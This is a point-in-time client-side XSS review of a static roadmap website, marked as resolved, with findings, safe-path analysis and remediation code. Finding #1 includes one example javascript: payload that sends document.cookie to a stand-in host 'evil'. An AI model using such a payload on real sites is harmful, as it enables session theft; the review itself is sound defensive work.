# Client-side XSS / Injection Review — ProtectEU Roadmap

> ✅ **RESOLVED — all actionable findings fixed in commit `6f3c2d8` (2026-06-25).** This is the
> point-in-time review, kept as-is for transparency; report files are not rewritten after
> remediation. The live site now applies the recommended fixes (URL-scheme guard on external
> links that blocks `javascript:`/`data:`, `rel="noopener noreferrer"` + referrer policy, strict
> Content-Security-Policy, and removal of the `innerHTML` branch). The exploits described below
> no longer apply. See [`../SECURITY.md`](../SECURITY.md).

**Scope:** DOM-based / reflected / stored XSS and client-side injection on a static
GitHub Pages site (plain HTML/CSS/vanilla-JS). Sources of untrusted input treated as
tainted: URL params (`?id`, `?roadmap`, `?data`), URL hash, and **all string fields in
`data/*.json`** (assume a future malicious edit or compromised upstream).

**Method:** Taint trace from every source to every dangerous sink across
`assets/js/*.js` and all `*.html`.

**Overall verdict:** No *currently-reachable* code execution path was found — the site
is close to safe by construction (DOM is built with `textContent`, params are validated
or `find()`-looked-up, the one `innerHTML` sink has no caller). The real exposure is a
**single class of latent vulnerability**: every external link (`extLink`) sets `href`
from JSON **with no URL-scheme validation**, so one malicious string in `data/*.json`
(`source_url`, `url`, `archive_url`) yields a clickable `javascript:` link. There is
also a reverse-tabnabbing gap (`rel` missing `noreferrer`) and a latent `innerHTML`
footgun in the shared `el()` helper.

---

## Findings

| # | Issue | File:Line | Severity | Likelihood | Exploit scenario | Fix |
|---|-------|-----------|----------|------------|------------------|-----|
| 1 | `extLink()` sets `href` directly from a JSON string with **no scheme allow-list** — `javascript:`/`data:` URLs become clickable | `assets/js/app.js:214-225` (def); callers: `render-initiative.js:147,186`, `render-sources.js:57,59` | **High** | Med (requires a malicious/compromised JSON edit, which is in-scope per the threat model) | If `data/sources.json` had `"url": "javascript:fetch('//evil/c?'+document.cookie)"`, `render-sources.js:57` renders `extLink(s.url,...)` → `<a href="javascript:...">Canonical source</a>`. A visitor **clicking the link runs attacker JS** in the site origin. Same via `claim.source_url` (claim citation / primary-docs link) and `s.archive_url`. `data:text/html` is also accepted and equally dangerous on click. | In `extLink`, validate the scheme before assigning `href`. Reject anything not `http:`/`https:` (and the relative/anchor links the code also uses). See remediation below. |
| 2 | `el()` `html` branch sinks straight into `innerHTML` | `assets/js/app.js:181` (`else if (k === "html") node.innerHTML = v;`) | **Med** (latent) | Low (no current caller) | No render file currently passes `{html:...}` (verified: `grep "html:" render-*.js` → none). But the helper is shared/exported; the moment anyone writes `el("p",{html: claim.text})` instead of `{text: claim.text}`, stored JSON becomes a stored-XSS sink with no warning. A single typo (`html` vs `text`) is silent and catastrophic. | Either remove the `html` branch entirely (nothing uses it), or hard-gate it so it cannot receive tainted data — e.g. require an explicit `trustedHtml` key and document it, or sanitize. Cheapest correct fix: delete the branch. |
| 3 | External links use `rel="noopener"` but **not `noreferrer`** — reverse tabnabbing / referrer leak | `assets/js/app.js:218` | **Low** | Med | All `extLink` anchors get `target="_blank"` + `rel="noopener"`. `noopener` already neutralizes the `window.opener` tabnabbing attack in modern browsers, so this is mostly defense-in-depth + privacy: the full referrer URL is still sent to the destination. If a JSON `url` points to an attacker host, that host learns the exact page (and could attempt referrer-based correlation). | Change `rel: "noopener"` to `rel: "noopener noreferrer"`. One-line change, covers every external link. |
| 4 | JSON `src.id` interpolated into an `href` fragment without encoding | `assets/js/render-roadmap.js:146` (`href: \`sources.html#src-${src.id}\``) | **Low** | Low | `href` prefix is the hardcoded `sources.html#` — scheme is fixed, so this is **not** a `javascript:` vector. A weird `src.id` only corrupts the fragment/anchor (broken link), not code execution. Listed for completeness. | Optional: `encodeURIComponent(src.id)`. Not security-critical given the fixed `sources.html#` prefix. |

---

## What is already safe, and why

These were checked and found **not** exploitable:

- **`?id` (initiative detail).** `render-initiative.js:29` reads it, then only uses it in
  `initiatives.find(i => i.id === id)` (line 39) and re-emits it via
  `encodeURIComponent` into internal hrefs. It never reaches `innerHTML`, `href` scheme,
  `eval`, or `setAttribute`. The "not found" message uses `el("p",{text: ...})`
  (`notFound`, line 228) — `textContent`, not HTML. **Safe.**

- **`?roadmap` (home page).** `render-roadmap.js:42-43` accepts it only if
  `MANIFEST.roadmaps.some(r => r.id === fromUrl)`; any unknown value falls back to
  `MANIFEST.default`. So it can never inject an arbitrary string into the later
  `fetch(entry.file)` or into any sink — it can only select an already-whitelisted file.
  **Safe.**

- **`?data` switch.** `dataMode()` (`app.js:26-29`) collapses anything that isn't the
  literal `"dev"` to `"real"`, and the path comes from the fixed `DATA_PATHS` table
  (lines 18-24), not from the param. No path-injection into `fetch`. **Safe.**

- **The whole DOM is built with `textContent`.** Every render path uses
  `el(tag, {text: ...})` / `document.createTextNode` / `.append(string)`. `String(child)`
  in `el()` (`app.js:189`) and `node.append(...)` insert text nodes, not parsed HTML.
  Tainted strings like `item.name`, `claim.text`, `claim.quote`, `s.title`, `s.note`,
  `r.label`, `m.label` render as inert text — angle brackets show literally, no element
  is created. This is the structural reason the site is largely safe.

- **`setAttribute(k, v)` never takes an attacker-controlled attribute *name*.** The only
  dynamic-key `setAttribute` is inside `el()` (`app.js:185`); every `k` originates from
  **hardcoded** object-literal keys in the source (`class`, `href`, `aria-*`, `data-dim`,
  etc.), never from JSON or URL. JSON values that do flow into attributes
  (`class: \`badge status-${item.status}\``, `data-status`, `data-value`, `title`,
  `aria-label`) land as **attribute values**, which the DOM treats as inert strings — no
  attribute-name injection, no event-handler injection. (CSS class names from
  `status-${...}` are cosmetic only.)

- **`Object.assign(node.dataset, v)` is dead code.** The `dataset` branch (`app.js:182`)
  has **no caller** (`grep "dataset:" assets/js` → none). No prototype-pollution /
  DOM-clobbering path via dataset from JSON. (The `__proto__`-style pollution concern in
  the `el()` attribute loop is also moot: the loop only ever runs over hardcoded literal
  keys, and assigning to a single DOM node's attributes/properties does not pollute
  `Object.prototype`.)

- **`theme.js`** reads `localStorage`/`matchMedia` and writes a fixed `data-theme`
  attribute with one of two literal values (`"light"`/`"dark"`). No untrusted input
  reaches a sink. **Safe.**

- **No `eval`, `new Function`, `document.write`, `outerHTML`, or `insertAdjacentHTML`**
  anywhere in `assets/js/` (grep-confirmed). The only `innerHTML` is the unused `el()`
  `html` branch (Finding #2).

- **HTML templates are static.** All five page templates mount dynamic content into empty
  `[data-*]` containers; there is no inline server templating, no inline event handlers
  in markup, and the only inline `<script>` is `theme.js` loaded by `src`. **Safe.**

---

## Concrete remediation

**Finding #1 — scheme-validate `extLink` (do this first).** Replace the `href`
assignment so non-http(s) schemes can never reach the DOM. Note `extLink` is also called
for what are effectively external URLs only, so an http/https allow-list is correct here:

```js
// assets/js/app.js — replace the body of extLink's href handling
function safeHref(url) {
  try {
    const u = new URL(url, location.href);      // resolves relative too
    return (u.protocol === "https:" || u.protocol === "http:") ? u.href : "#";
  } catch {
    return "#";                                  // unparseable -> inert
  }
}

export function extLink(href, label, extraClass = "") {
  const safe = safeHref(href);
  return el("a", {
    class: `ext-link${extraClass ? " " + extraClass : ""}`,
    href: safe,
    rel: "noopener noreferrer",                  // Finding #3 folded in
    target: "_blank",
  }, [ /* …unchanged children… */ ]);
}
```

This single change closes #1 (`javascript:`/`data:` blocked at the only external-link
factory) and #3 simultaneously. If you prefer to keep rendering a visibly-broken link
text rather than `#`, render a `<span>` instead of an `<a>` when `safeHref` rejects.

**Finding #2 — remove the unused `innerHTML` branch:**

```js
// assets/js/app.js, in el(): delete this line
else if (k === "html") node.innerHTML = v;
```

Nothing calls it; deleting it removes the only `innerHTML` sink in the codebase and makes
"build DOM via `el()`" XSS-safe by construction.

**Finding #3 —** already covered by the `extLink` change above (`rel: "noopener noreferrer"`).

**Finding #4 (optional):** `href: \`sources.html#src-${encodeURIComponent(src.id)}\`` in
`render-roadmap.js:146`.
